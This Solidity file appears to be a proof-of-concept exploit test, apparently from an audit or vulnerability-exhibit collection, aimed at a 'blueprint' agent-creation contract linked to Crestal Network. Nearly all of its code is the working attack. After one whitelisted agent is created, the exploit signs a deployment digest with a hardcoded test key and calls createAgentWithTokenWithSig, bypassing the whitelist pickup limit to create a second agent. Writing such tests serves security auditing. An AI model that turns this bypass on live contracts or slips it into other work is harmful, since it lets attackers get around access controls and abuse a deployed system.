// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_96_L03_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }
}

contract Exploit_96_L03_r1 is ExhibitHarness {
    SimpleNFT_96_L03_r1 private nft;
    address private signer;
    bytes32 private firstRequest;

    uint256 private constant PK = 0xA11CE;

    function exploit() internal override {
        signer = vm.addr(PK);
        _impact("token_decimals", 18);

        _setup();
        _createFirstAgent();
        _bypassSecondAgent();
    }

    function _setup() private {
        blueprint.addWhitelistAddress(signer);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        nft = new SimpleNFT_96_L03_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);

        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), 100e18);
    }

    function _createFirstAgent() private {
        vm.prank(signer);
        firstRequest = blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(0x1111)),
            "proposal-one",
            address(0),
            "https://app.crestal.network",
            1
        );

        assertTrue(firstRequest != bytes32(0), "first agent failed");
        assertEq(uint256(blueprint.whitelistUsers(signer)), 2, "signer not in Pickup");
    }

    function _bypassSecondAgent() private {
        bytes32 projectId2 = bytes32(uint256(0x2222));
        string memory proposal2 = "proposal-two";
        string memory url2 = "https://app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId2, proposal2, url2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeCall(
            blueprint.createAgentWithTokenWithSig,
            (projectId2, proposal2, address(0), url2, address(mockToken), sig)
        );

        bool ok = _bypass("whitelistPickupBypassViaTokenSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(signer) != firstRequest,
            "no second agent created"
        );
        assertEq(blueprint.getLatestUserProjectID(signer), projectId2, "second project not set");
    }
}
